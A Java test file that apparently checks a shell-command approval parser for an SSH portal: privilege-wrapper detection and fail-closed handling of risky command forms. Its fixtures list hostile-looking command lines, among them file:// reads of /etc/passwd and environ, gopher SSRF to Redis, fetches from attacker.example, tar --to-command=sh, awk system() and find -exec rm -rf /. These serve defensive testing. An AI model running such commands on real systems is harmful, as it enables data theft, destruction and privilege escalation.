            reads("env -- ls", "env", "ls"),
            reads("env - ls", "env", "ls"),
            reads("env -i --unset=HOME --chdir=/tmp ls", "env", "ls"),
            reads("env -u HOME ls", "env", "ls"),
            reads("env", "env"),
            reads("timeout --kill-after=2 --signal=TERM 5 ls", "timeout", "ls"),
            reads("timeout -- 5 ls", "timeout", "ls"),
            reads("timeout -k 2 -s TERM 5 ls", "timeout", "ls"),
            reads("nice -- ls", "nice", "ls"),
            reads("nice --adjustment=5 -n 10 ls", "nice", "ls"),
            reads("nice", "nice"),
            reads("ionice -- ls", "ionice", "ls"),
            reads("ionice --class=2 --classdata=0 ls", "ionice", "ls"),
            reads("ionice -c 2 -n 0 ls", "ionice", "ls"),
            reads("ionice -p 1234", "ionice"),
            reads("ionice", "ionice"),
            reads("stdbuf -- ls", "stdbuf", "ls"),
            reads("stdbuf --input=0 --output=L --error=L ls", "stdbuf", "ls"),
            reads("stdbuf -i 0 ls", "stdbuf", "ls"),
            reads("nohup -- ls", "nohup", "ls"),
            reads("setsid -- ls", "setsid", "ls"),
            reads("command -- ls", "command", "ls"),
            reads("command -p ls", "command", "ls"),
            reads("command -v ls", "command"),
            reads("command -V ls", "command"),
            reads("command -pv ls", "command"),
            reads("command -pV ls", "command"),
            reads("builtin -- echo hi", "builtin", "echo"),
            reads("exec -- ls", "exec", "ls"),
            reads("exec -c -l -a alt ls", "exec", "ls"),
            reads("doas -- ls", "doas", "ls"),
            reads("doas -n -u root ls", "doas", "ls"),
            reads("pkexec -- ls", "pkexec", "ls"),
            reads("pkexec --user=root --keep-cwd ls", "pkexec", "ls"),
            reads("pkexec --user root --disable-internal-agent ls", "pkexec", "ls"),
            reads("sed -- --expression 's/a/b/g' /etc/hosts", "sed"),
            reads("sed --expression='s/a/b/g' --posix /etc/hosts", "sed"),
            reads("sed -l 80 -n 'p' /etc/hosts", "sed"),
            reads("sed -l 0 -n 'p' /etc/hosts", "sed"),
            reads("sed -e", "sed"),
            reads("sed 'y/abc/xyz/; # comment\n1,5p' /etc/hosts".replace("\n", " ; "), "sed"),
            reads("sed '/[:alpha:][^]]/p' /etc/hosts", "sed"),
            reads("sed '/[[:digit:]]/p' /etc/hosts", "sed"),
            reads("sed '\\#abc#p' /etc/hosts", "sed"),
            reads("awk -- --posix '{print $1}' /etc/hosts", "awk"),
            reads("awk --assign=x=1 -v y=2 -F: '{print $1}' /etc/hosts", "awk"),
            reads("tar -t -- --verbose a.tar", "tar"),
            reads("tar --version", "tar"),
            reads("tar --help", "tar"),
            reads("tar -tzvf a.tar.gz", "tar"),
            reads("tar -tjf a.tar.bz2", "tar"),
            reads("tar -tJf a.tar.xz", "tar"),
            reads("git diff -- --version", "git"),
            reads("git log --format=%H", "git"),
            reads("git --version", "git"),
            reads("git --no-pager status", "git"),
            reads("git show HEAD --stat", "git"),
            reads("git rev-parse --show-toplevel", "git"),
            reads("git describe --tags", "git"),
            reads("git ls-files", "git"),
            reads("git ls-tree HEAD", "git"),
            reads("git cat-file -p HEAD", "git"),
            reads("git blame README.md", "git"),
            reads("git shortlog -sn", "git"),
            reads("git rev-list --count HEAD", "git"),
            reads("git merge-base main develop", "git"),
            reads("git for-each-ref", "git"),
            reads("git name-rev HEAD", "git"),
            reads("git version", "git"),
            reads("git help", "git"),
            reads("git help -a", "git"),
            reads("git help --all", "git"),
            reads("git help -g", "git"),
            reads("git help --guides", "git"),
            reads("git", "git"),
            reads("curl -- https://example.com", "curl"),
            reads("curl --version", "curl"),
            reads("curl --help", "curl"),
            reads("curl -V", "curl"),
            reads("curl -h", "curl"),
            reads("curl -sV", "curl"),
            reads("curl -sSL https://example.com", "curl"),
            reads("curl -H 'Accept: application/json' -m 5 --user-agent probe http://example.com", "curl"),
            reads("curl --header 'Accept: text/plain' --header='X-Mode: check' -H'X-Pin: 1' https://example.com", "curl"),
            reads("curl -sH 'Accept: */*' -m5 https://example.com", "curl"),
            reads("wget --version https://example.com", "wget"),
            reads("wget --spider -- https://example.com", "wget"),
            reads("sort -- --reverse /etc/hosts", "sort"),
            reads("rsync --dry-run -- -a b", "rsync"),
            reads("rsync -avzn src dst", "rsync"),
            reads("rsync -n src dst", "rsync"),
            reads("rsync --list-only src dst", "rsync"),
            reads("echo \"hello\\xworld\" $HOME", "echo"),
            reads("echo `pwd`", "pwd", "echo"),
            reads("cat </tmp/ignored", "cat"),
            reads("sh -- $ARG", "sh"),
            reads("sh +x -c id", "sh", "id")
        ));

        assertIncomplete(List.of(
            "cat </tmp/ignored 2>&1",
            "find /tmp -exec echo hi \\;",
            "cat <>/tmp/ignored 2>&1",
            "doas",
            "doas $OPT ls",
            "doas -u",
            "doas -u $USER ls",
            "doas --bad ls",
            "pkexec",
            "pkexec $OPT ls",
            "pkexec --user",
            "pkexec --user $USER ls",
            "pkexec --bad ls",
            "su -c id",
            "runuser -u root id",
            "env $OPT ls",
            "env -u",
            "env -u $VAR ls",
            "env -S 'id'",
            "timeout",
            "timeout $OPT 5 ls",
            "timeout --unknown 5 ls",
            "timeout -s",
            "timeout -s $SIG 5 ls",
            "timeout 5",
            "timeout $DUR ls",
            "nice $OPT ls",
            "nice -n",
            "nice -n $PRI ls",
            "nice --bad ls",
            "ionice $OPT ls",
            "ionice -c",
            "ionice -c $CLS ls",
            "ionice -p",
            "ionice -p $PID",
            "ionice --bad ls",
            "stdbuf",
            "stdbuf $OPT ls",
            "stdbuf -o",
            "stdbuf -o $MOD ls",
            "stdbuf --bad ls",
            "nohup",
            "nohup --",
            "setsid",
            "setsid $OPT ls",
            "setsid --bad ls",
            "command",
            "command $OPT ls",
            "command --bad ls",
            "builtin",
            "builtin --",
            "exec",
            "exec $OPT ls",
            "exec -a",
            "exec -a $NM ls",
            "exec --bad ls",
            "time ls",
            "sh -$OPT id",
            "sh +c id",
            "sh -c",
            "sh -c $CODE",
            "sh -c 'ls &&'",
            "echo \"trailing\\",
            "echo ${VAR}",
            "echo $((1+2))",
            "echo $/",
            "echo `unterminated",
            "echo `echo \\\\`",
            "echo `false &&`",
            "echo \"unclosed",
            "echo $(id",
            "echo $( )",
            "echo &>(id)",
            "echo &>&1",
            "echo >&(id)",
            "sed --unknown /etc/hosts",
            "sed -f /tmp/script.sed /etc/hosts",
            "sed -f 'sudo id' /etc/hosts",
            "sed '/abc/e' /etc/hosts",
            "sed 's/abc' /etc/hosts",
            "sed 's/abc/def' /etc/hosts",
            "sed 's/abc/def/e' /etc/hosts",
            "sed 'y/abc' /etc/hosts",
            "sed 'y/abc/def' /etc/hosts",
            "sed '/abc' /etc/hosts",
            "sed '\\#abc' /etc/hosts",
            "sed 's/[[:alpha:/x/' /etc/hosts",
            "awk --unknown '{print}' /etc/hosts",
            "awk -E /tmp/p.awk /etc/hosts",
            "awk '{ system(\"id\") }' /etc/hosts",
            "awk '{ print $1 | \"cat\" }' /etc/hosts",
            "find /tmp -exec",
            "find /tmp -exec 'sudo id' \\;",
            "find /tmp -exec echo sudo \\;",
            "git --unknown-flag",
            "git -- --version",
            "git --no-pager",
            "git clean -fd",
            "git rm -rf .",
            "git reset HEAD~1",
            "git checkout -- .",
            "git push origin main",
            "git clone https://example.com/repo /tmp/out",
            "git bundle create /tmp/out.bundle HEAD",
            "git init /tmp/newrepo",
            "git branch -D main",
            "git tag v9.9.9",
            "git help -w status",
            "git help --web status",
            "curl -H @/etc/hostname https://example.com",
            "curl -H '@/etc/hostname' https://example.com",
            "curl -H ' @/etc/hostname' https://example.com",
            "curl -H@/etc/hostname https://example.com",
            "curl -sH @/etc/hostname https://example.com",
            "curl -sH@/etc/hostname https://example.com",
            "curl --header @/etc/hostname https://example.com",
            "curl --header=@/etc/hostname https://example.com",
            "curl --header='' https://example.com",
            "curl -H",
            "curl --header",
            "curl --max-time",
            "curl -m",
            "curl -b /etc/hosts https://example.com",
            "rsync -v --bogus a b"
        ));

        CommandLineAnalysis suLine = analyze("su -c 'whoami'");
        assertThat(suLine.isComplete()).isFalse();
        assertThat(suLine.usesSudo()).isTrue();

        CommandLineAnalysis pipeToSudo = analyze("find /tmp -exec bash -c 'sudo id' +");
        assertThat(pipeToSudo.isComplete()).isFalse();
        assertThat(pipeToSudo.usesSudo()).isTrue();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0693")
    @Test
    @DisplayName("All extended privilege wrappers mark usesSudo and unwrap inner commands cleanly")
    void extendedPrivilegeWrappersMarkSudoAndUnwrap() {
        List<Reads> completePrivilege = List.of(
            reads("run0 id", "run0", "id"),
            reads("run0 -u root --no-ask-password id", "run0", "id"),
            reads("run0 --user=root --pipe -- id", "run0", "id"),
            reads("sudo-rs id", "sudo-rs", "id"),
            reads("sudo-rs -u root -n ls /tmp", "sudo-rs", "ls"),
            reads("sudo-rs --user=root id", "sudo-rs", "id"),
            reads("sudo-rs -l", "sudo-rs"),
            reads("gosu root id", "gosu", "id"),
            reads("gosu 0:0 ls /tmp", "gosu", "ls"),
            reads("su-exec root id", "su-exec", "id"),
            reads("su-exec app sh -c \"id\"", "su-exec", "sh", "id"),
            reads("pfexec id", "pfexec", "id"),
            reads("pfexec -P all id", "pfexec", "id"),
            reads("pfexec -- id", "pfexec", "id"),
            reads("setpriv --reuid=0 id", "setpriv", "id"),
            reads("setpriv --reuid 0 --regid 0 --clear-groups -- id", "setpriv", "id"),
            reads("env run0 id", "env", "run0", "id"),
            reads("timeout 5 gosu root id", "timeout", "gosu", "id"));
        for (Reads expected : completePrivilege) {
            CommandLineAnalysis analysis = analyze(expected.line());
            assertThat(analysis.isComplete()).as(expected.line()).isTrue();
            assertThat(analysis.usesSudo()).as(expected.line()).isTrue();
            assertThat(analysis.names()).as(expected.line()).containsExactlyElementsOf(expected.names());
        }

        List<String> incompletePrivilege = List.of(
            "run0",
            "run0 --setenv=LD_PRELOAD=/tmp/x id",
            "run0 -u",
            "run0 -u $USER id",
            "run0 $OPT id",
            "sudo-rs",
            "sudo-rs -x id",
            "gosu",
            "gosu root",
            "gosu $USER id",
            "gosu --version id",
            "su-exec",
            "su-exec root",
            "su-exec -x id",
            "pfexec",
            "pfexec -P",
            "pfexec -x id",
            "setpriv",
            "setpriv --reuid",
            "setpriv --unknown id",
            "/usr/bin/run0 id",
            "/usr/bin/gosu root id",
            "/usr/bin/setpriv --reuid=0 id",
            "xargs run0 id",
            "xargs setpriv --reuid=0 id",
            "find /tmp -exec gosu root id \\;");
        for (String line : incompletePrivilege) {
            CommandLineAnalysis analysis = analyze(line);
            assertThat(analysis.isComplete()).as(line).isFalse();
            assertThat(analysis.usesSudo()).as(line).isTrue();
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0694")
    @Test
    @DisplayName("Busybox always fails closed as INCOMPLETE and flags usesSudo for privilege applets or nested privilege wrappers")
    void busyboxFailsClosedAndDetectsPrivilegeApplets() {
        List<Reads> privilegedBusybox = List.of(
            reads("busybox su", "busybox", "su"),
            reads("busybox su -c id", "busybox", "su"),
            reads("busybox sudo id", "busybox", "sudo", "id"),
            reads("busybox sh -c \"sudo id\"", "busybox", "sh", "sudo", "id"),
            reads("busybox ash -c \"run0 id\"", "busybox", "ash"),
            reads("env busybox su -c id", "env", "busybox", "su"));
        for (Reads expected : privilegedBusybox) {
            CommandLineAnalysis analysis = analyze(expected.line());
            assertThat(analysis.isComplete()).as(expected.line()).isFalse();
            assertThat(analysis.usesSudo()).as(expected.line()).isTrue();
            assertThat(analysis.names()).as(expected.line()).containsExactlyElementsOf(expected.names());
        }

        CommandLineAnalysis pathBusybox = analyze("/bin/busybox su");
        assertThat(pathBusybox.isComplete()).isFalse();
        assertThat(pathBusybox.usesSudo()).isTrue();

        List<Reads> nonPrivilegedBusybox = List.of(
            reads("busybox sh -c id", "busybox", "sh", "id"),
            reads("busybox rm -rf /tmp/x", "busybox", "rm"),
            reads("busybox ls /tmp", "busybox", "ls"),
            reads("busybox", "busybox"),
            reads("busybox --list", "busybox"),
            reads("busybox $APPLET", "busybox"));
        for (Reads expected : nonPrivilegedBusybox) {
            CommandLineAnalysis analysis = analyze(expected.line());
            assertThat(analysis.isComplete()).as(expected.line()).isFalse();
            assertThat(analysis.usesSudo()).as(expected.line()).isFalse();
            assertThat(analysis.names()).as(expected.line()).containsExactlyElementsOf(expected.names());
        }
        assertThat(analyze("git").isComplete()).isTrue();
        assertThat(analyze("git help --all").isComplete()).isTrue();
        assertThat(analyze("curl - https://example.com").isComplete()).isFalse();
        assertThat(analyze("curl -H '' https://example.com").isComplete()).isFalse();
        assertIncomplete(List.of(
            "git help status",
            "git help -- status",
            "git help -w status",
            "git --help status",
            "git status --help",
            "git log --help",
            "git diff --help",
            "git show --help",
            "git status --help=web",
            "curl -- --version https://example.com",
            "curl file:///proc/self/environ",
            "curl file:///etc/%73hadow",
            "curl -- file:///etc/passwd",
            "curl gopher://127.0.0.1:6379/_FLUSHALL",
            "curl dict://127.0.0.1:11211/stats",
            "curl smtp://127.0.0.1:25",
            "curl tftp://127.0.0.1/boot",
            "curl ldap://127.0.0.1/cn=root",
            "curl smb://127.0.0.1/share",
            "curl ftp://example.com/a",
            "curl sftp://example.com/a",
            "curl telnet://127.0.0.1:23",
            "curl example.com",
            "curl https://",
            "curl https:///path",
            "curl http://?q=1",
            "curl http://#frag",
            "curl 'http:// host'",
            "curl ''",
            "curl -s",
            "curl -AV",
            "curl -HV",
            "wget --spider file:///etc/passwd",
            "wget --spider -- ftp://example.com/a",
            "wget --spider example.com",
            "git --paginate log",
            "git log --paginate",
            "git diff /etc/hosts /dev/null",
            "git diff -- /etc/hosts /dev/null",
            "git log -O/etc/shadow",
            "tar -tf attacker.example:/a.tar",
            "tar -tf user@attacker.example:a.tar",
            "tar --list --file=attacker.example:a.tar",
            "rsync -n user@attacker.example:/tmp/src /tmp/dst",
            "rsync --list-only attacker.example::mod",
            "curl 'http://example.com\u00A0-o\u00A0out.txt'"));

        assertReadsCompletely(List.of(
            reads("tar --force-local -tf host:a.tar", "tar"),
            reads("tar --force-local --list --file=host:a.tar", "tar")));

        for (String shellSudo : List.of(
            "sh -c -e 'sudo id'",
            "bash -c -- 'sudo id'",
            "bash -o errexit -c 'sudo id'"
        )) {
            CommandLineAnalysis analysis = analyze(shellSudo);
            assertThat(analysis.usesSudo()).as(shellSudo).isTrue();
        }
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0695")
    @Test
    @DisplayName("Shell -o/+o/-O/+O option boundaries, duplicate -c, wget bare dash, and tar/git/rsync operand rules enforce fail-closed invariants")
    void shellOptionsAndSharedUtilityOperandBoundaries() {
        assertReadsCompletely(List.of(
            reads("sh +o errexit -c 'ls'", "sh", "ls"),
            reads("bash -O extglob -c 'ls'", "bash", "ls"),
            reads("tar -t -", "tar"),
            reads("tar tv", "tar"),
            reads("tar tvf a.tar member:1", "tar"),
            reads("tar --list --file a.tar", "tar"),
            reads("tar --force-local --list --file host:a.tar", "tar"),
            reads("tar -tfa.tgz", "tar"),
            reads("tar --force-local -tfhost:a.tgz", "tar"),
            reads("tar --force-local -t host:a.tar", "tar"),
            reads("tar -tf host:a.tar --force-local", "tar"),
            reads("tar -t -Cdir --force-local -f host:a.tar", "tar"),
            reads("tar -t --directory dir --force-local -f host:a.tar", "tar"),
            reads("tar -tf --force-local", "tar"),
            reads("git status -", "git"),
            reads("git diff -- fileA", "git"),
            reads("git diff HEAD", "git")
        ));

        for (Reads shellSudo : List.of(
            reads("bash +o errexit -c 'sudo id'", "bash", "sudo", "id"),
            reads("bash +O extglob -c 'sudo id'", "bash", "sudo", "id")
        )) {
            CommandLineAnalysis analysis = analyze(shellSudo.line());
            assertThat(analysis.isComplete()).as(shellSudo.line()).isTrue();
            assertThat(analysis.usesSudo()).as(shellSudo.line()).isTrue();
            assertThat(analysis.names()).as(shellSudo.line()).containsExactlyElementsOf(shellSudo.names());
        }

        for (String shellSudoIncomplete : List.of(
            "bash -o $OPT -c 'sudo id'",
            "bash +O $OPT -c 'sudo id'",
            "sh -c -c 'sudo id'"
        )) {
            CommandLineAnalysis analysis = analyze(shellSudoIncomplete);
            assertThat(analysis.isComplete()).as(shellSudoIncomplete).isFalse();
            assertThat(analysis.usesSudo()).as(shellSudoIncomplete).isTrue();
        }

        assertIncomplete(List.of(
            "wget --spider - https://example.com",
            "sh -O extglob -c 'ls'",
            "sh +O extglob -c 'ls'",
            "bash -o",
            "bash -O",
            "bash -ec -c 'ls'",
            "tar --list --file attacker.example:a.tar",
            "tar -",
            "tar -- --verbose -tf a.tar",
            "tar -f a.tar",
            "tar -t -C",
            "tar -L -c -L --use-compress-program=sh -f a.tar src",
            "tar -Lcf a.tar src",
            "tar -Hcf a.tar src",
            "tar -b -c -f a.tar src",
            "tar -bcf 20 a.tar src",
            "tar Lcf a.tar src",
            "tar Hcf a.tar src",
            "tar -t -L -f a.tar",
            "tar -t -H -f a.tar",
            "tar -tfhost:a.tgz",
            "tar Ftf a.tar",
            "tar Ttf a.tar",
            "tar -t attacker.example:a.tar",
            "tar -t --directory --force-local -f attacker.example:a.tar",
            "tar -tf attacker.example:a.tar --directory --force-local",
            "tar -t -C --force-local -f attacker.example:a.tar",
            "tar -tf attacker.example:a.tar -C --force-local",
            "tar -tC --force-local -f attacker.example:a.tar",
            "tar tCf --force-local attacker.example:a.tar",
            "tar -t -C -- -f attacker.example:a.tar",
            "git diff fileA fileB",
            "git diff -- a.txt b.txt",
            "git diff -- sub/a.txt sub/b.txt",
            "git diff a.txt -- b.txt",
            "git diff HEAD -- fileA fileB",
            "git diff -- '~/secret'",
            "git diff -- '\\secret'",
            "git diff -- ..",
            "git diff -- ../secret",
            "git diff -- '..\\secret'",
            "git diff -- ./secret",
            "git diff -- '.\\secret'",
            "rsync --list-only rsync://attacker.example/mod",
            "rsync -n RSYNC://attacker.example/mod /tmp/dst"
        ));
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0696")
    @Test
    @DisplayName("Dynamic arguments on all monitored utilities fail closed, find -exec dynamic head marks sudo, and sed -l option order preserves expression scanning")
    void dynamicArgumentsOnMonitoredUtilitiesAndSedShortFlagOrderingFailClosed() {
        RuleApprovalPolicy policy = new RuleApprovalPolicy();
        CommandNames approved = new CommandNames(Stream.of(
            "echo", "find", "sed", "awk", "gawk", "mawk", "nawk", "tar", "git", "curl", "wget", "sort", "uniq", "rsync"
        ).map(name -> (io.github.jaeseongs95.opermand.domain.command.PolicyName) new LinuxPolicyName(name)).toList());
        TargetRule rule = new TargetRule(
            new TargetId("prod"), TargetConnection.of("a".repeat(64)), new ProfileAlias("writer"), TargetOs.LINUX,
            approved, new CommandNames(List.of()), Toggle.OFF, Toggle.OFF, Toggle.OFF, Toggle.OFF, SourceContract.NONE
        );
        RuleLookup lookup = new RuleLookup.Rule(rule);

        List<String> dynamicUtilityCommands = List.of(
            "find . $(echo -delete)",
            "find . $(echo -exec) $(echo rm) -rf / \\;",
            "find . $FLAG",
            "find . `echo -delete`",
            "find . *",
            "sed -e $(echo '1e id') /etc/passwd",
            "sed $SCRIPT /etc/passwd",
            "sed `echo -i` /etc/passwd",
            "sed 's/a/b/' *",
            "awk $PROG /etc/passwd",
            "gawk $(echo '{ system(\"id\") }') /etc/passwd",
            "mawk `echo '{ print }'` /etc/passwd",
            "nawk '{ print }' *",
            "tar -t $(echo --to-command=sh) -f archive.tar",
            "tar -t $(echo -x) -f archive.tar",
            "tar -tf $ARCHIVE",
            "tar -tf *",
            "git log $(echo --output=/tmp/out)",
            "git diff $TARGET",
            "git status `echo --help`",
            "git diff *",
            "curl -H $(echo @/etc/hosts) https://example.com",
            "curl -H $HDR https://example.com",
            "curl `echo -o` /tmp/out https://example.com",
            "curl https://example.com/*",
            "wget --spider --header=$(echo x) https://example.com",
            "wget --spider $URL",
            "wget --spider `echo -O` /tmp/out https://example.com",
            "wget --spider https://example.com/*",
            "sort $(echo -o) /tmp/out /etc/passwd",
            "sort $OPT /etc/passwd",
            "sort `echo -o` /tmp/out /etc/passwd",
            "sort *",
            "uniq *",
            "uniq $FILES",
            "uniq $(echo /tmp/in) /tmp/out",
            "uniq `echo /tmp/in`",
            "rsync --dry-run $(echo --no-dry-run) /src /dst",
            "rsync -n $FLAGS /src /dst",
            "rsync -n `echo --delete` /src /dst",
            "rsync -n /src/* /dst"
        );
        for (String line : dynamicUtilityCommands) {
            CommandText text = new CommandText(line);
            CommandLineAnalysis analysis = grammar.analyze(text);
            assertThat(analysis.isComplete()).as(line).isFalse();
            assertThat(rule.approves(analysis)).as(line).isFalse();
            DecisionReason reason = policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(text, analysis), false, false);
            assertThat(reason).as(line).isEqualTo(DecisionReason.NO_MATCHING_RULE);
        }

        for (String dynamicExecSudo : List.of(
            "find . -exec $(echo sudo) id \\;",
            "find . -exec $CMD id \\;",
            "find . -exec sh -c $(echo 'sudo id') \\;",
            "find . $(echo -exec) sudo id \\;",
            "find . $FLAG sudo id \\;",
            "find . -exec busybox $CMD \\;",
            "find . -exec /bin/busybox $CMD \\;",
            "tar -t --to-command='sudo id' -f a.tar",
            "tar -t --checkpoint-action=exec='sudo id' -f a.tar",
            "git -c core.sshCommand='sudo id' status",
            "rsync --rsh='sudo ssh' /src /dst",
            "sed -l -f sudo /etc/hosts",
            "sed -e $(echo '1p') sudo /etc/hosts"
        )) {
            CommandText text = new CommandText(dynamicExecSudo);
            CommandLineAnalysis analysis = grammar.analyze(text);
            assertThat(analysis.isComplete()).as(dynamicExecSudo).isFalse();
            assertThat(analysis.usesSudo()).as(dynamicExecSudo).isTrue();
            DecisionReason reason = policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(text, analysis), false, false);
            assertThat(reason).as(dynamicExecSudo).isEqualTo(DecisionReason.SUDO_NOT_ENABLED);
        }

        // sed -l rejects non-numeric lengths (inline or next token) and trailing missing value, preserving positional script inspection.
        for (String badSedL : List.of(
            "sed -l0e '1e id' /etc/passwd",
            "sed -l /etc/hosts",
            "sed -l -i 's/a/b/' /etc/hosts",
            "sed -l '' 'p' /etc/hosts",
            "sed -n 'p' -l",
            "sed -l -- -i 's/a/b/' /etc/hosts",
            "sed -X -- -i 's/a/b/' /etc/hosts"
        )) {
            CommandText sedLine = new CommandText(badSedL);
            CommandLineAnalysis sedAnalysis = grammar.analyze(sedLine);
            assertThat(sedAnalysis.isComplete()).as(badSedL).isFalse();
            assertThat(policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(sedLine, sedAnalysis), false, false))
                .as(badSedL)
                .isEqualTo(DecisionReason.NO_MATCHING_RULE);
        }
        assertThat(grammar.analyze(new CommandText("tar -tf sudo.tar")).usesSudo()).isFalse();
        assertThat(grammar.analyze(new CommandText("find . -name sudo")).usesSudo()).isFalse();
    }

    @VeridgerCase("SSH_PORTAL-TC-SEC-0697")
    @Test
    @DisplayName("Value-taking options before -- never desync end-of-options parsing in awk, sort, and git")
    void valueTakingOptionsBeforeDoubleDashNeverDesyncWatchedUtilities() {
        RuleApprovalPolicy policy = new RuleApprovalPolicy();
        CommandNames approved = new CommandNames(Stream.of(
            "awk", "gawk", "mawk", "nawk", "sort", "git", "sed"
        ).map(name -> (io.github.jaeseongs95.opermand.domain.command.PolicyName) new LinuxPolicyName(name)).toList());
        TargetRule rule = new TargetRule(
            new TargetId("prod"), TargetConnection.of("a".repeat(64)), new ProfileAlias("writer"), TargetOs.LINUX,
            approved, new CommandNames(List.of()), Toggle.OFF, Toggle.OFF, Toggle.OFF, Toggle.OFF, SourceContract.NONE
        );
        RuleLookup lookup = new RuleLookup.Rule(rule);

        List<String> desyncAndMissingValueCases = List.of(
            "awk -F -- -f /tmp/evil.awk /etc/hosts",
            "gawk --field-separator -- -f /tmp/evil.awk /etc/hosts",
            "gawk --field-separator -- -o/tmp/pwn '{ print 1 }' /etc/hosts",
            "gawk -F -- -o/tmp/pwn '{ print 1 }' /etc/hosts",
            "gawk -F -- -l filefuncs '{ print 1 }' /etc/hosts",
            "gawk -F -- -i /tmp/evil.awk '{ print 1 }' /etc/hosts",
            "gawk --assign -- -f /tmp/evil.awk /etc/hosts",
            "mawk -v -- -f /tmp/evil.awk /etc/hosts",
            "nawk -PF -- -f /tmp/evil.awk /etc/hosts",
            "gawk -Pv -- -f /tmp/evil.awk /etc/hosts",
            "awk -F",
            "awk -v",
            "awk -PF",
            "awk --field-separator",
            "awk --assign",
            "awk -X -- -f /tmp/evil.awk /etc/hosts",
            "awk --unknown -- -f /tmp/evil.awk /etc/hosts",
            "sort --key -- -o /tmp/pwn /etc/hosts",
            "sort --field-separator -- -o /tmp/pwn /etc/hosts",
            "sort --buffer-size -- -o /tmp/pwn /etc/hosts",
            "sort --parallel -- -o /tmp/pwn /etc/hosts",
            "sort --sort -- -o /tmp/pwn /etc/hosts",
            "sort --batch-size -- -o /tmp/pwn /etc/hosts",
            "sort -k -- -o /tmp/pwn /etc/hosts",
            "sort -t -- -o /tmp/pwn /etc/hosts",
            "sort -S -- -o /tmp/pwn /etc/hosts",
            "sort -rk -- -o /tmp/pwn /etc/hosts",
            "sort -rt -- -o /tmp/pwn /etc/hosts",
            "sort --key",
            "sort -k",
            "sort -t",
            "sort -S",
            "sort -X -- -o /tmp/pwn /etc/hosts",
            "sort -T /tmp/dir /etc/hosts",
            "git for-each-ref --format -- --help",
            "git for-each-ref --count -- --help",
            "git ls-files --format -- --help",
            "git ls-tree --format -- --help",
            "git log --format -- --help",
            "git log --max-count -- --help",
            "git log --since -- --help",
            "git log --until -- --help",
            "git log --author -- --help",
            "git log --grep -- --help",
            "git log -n -- --help",
            "git log -sn -- --help",
            "git rev-list -n -- --help",
            "git show -n -- --help",
            "git log --format",
            "git log --max-count",
            "git log -n",
            "git for-each-ref --count",
            "git diff --format a.txt b.txt",
            "git diff --count a.txt b.txt",
            "git diff -n a.txt b.txt",
            "git diff -n5 a.txt b.txt",
            "git log --unknown -- --help"
        );
        for (String line : desyncAndMissingValueCases) {
            CommandText text = new CommandText(line);
            CommandLineAnalysis analysis = grammar.analyze(text);
            assertThat(analysis.isComplete()).as(line).isFalse();
            assertThat(policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(text, analysis), false, false))
                .as(line)
                .isEqualTo(DecisionReason.NO_MATCHING_RULE);
        }

        // Consumed option values in awk still propagate unsafe/sudo signals.
        CommandLineAnalysis awkSudoVal = analyze("awk --assign x='sudo id' '{ print x }' /etc/hosts");
        assertThat(awkSudoVal.usesSudo()).isTrue();
        CommandLineAnalysis awkShortSudoVal = analyze("awk -v x='sudo id' '{ print x }' /etc/hosts");
        assertThat(awkShortSudoVal.usesSudo()).isTrue();
        assertThat(analyze("awk --field-separator '|' '{ print $1 }' /etc/hosts").isComplete()).isFalse();
        assertThat(analyze("awk -F '|' '{ print $1 }' /etc/hosts").isComplete()).isFalse();

        // Legitimate safe invocations remain COMPLETE and auto-approved under COMMAND_SET.
        for (String safeLine : List.of(
            "awk -F ',' '{ print $1 }' /etc/hosts",
            "awk -PF ',' '{ print $1 }' /etc/hosts",
            "awk --field-separator ',' --assign a=1 '{ print $1 }' /etc/hosts",
            "awk --field-separator=, --posix '{ print $1 }' /etc/hosts",
            "awk -v a=1 -va=2 '{ print a }' /etc/hosts",
            "sort -k 1,1 -t : -S 50% /etc/hosts",
            "sort -rk1,1 -t: -n -u /etc/hosts",
            "sort --key 1,1 --field-separator : --buffer-size 10M --parallel 2 --sort numeric --batch-size 4 /etc/hosts",
            "sort --key=1,1 --check=quiet --reverse /etc/hosts",
            "sort - /etc/hosts",
            "git for-each-ref --format '%(refname)' --count 5",
            "git for-each-ref --count=5 '--format=%(refname)'",
            "git log --max-count 5 --since yesterday --until now --author alice --grep fix --oneline",
            "git log -n 5 --oneline",
            "git log -n5 --oneline",
            "git shortlog -sn HEAD",
            "git blame -n README.md",
            "git rev-list --count HEAD",
            "git diff --stat -- fileA"
        )) {
            CommandText text = new CommandText(safeLine);
            CommandLineAnalysis analysis = grammar.analyze(text);
            assertThat(analysis.isComplete()).as(safeLine).isTrue();
            assertThat(policy.decideCommand(lookup, new ApprovalSubject.ShellCommand(text, analysis), false, false))
                .as(safeLine)
                .isEqualTo(DecisionReason.COMMAND_SET);
        }
    }
}
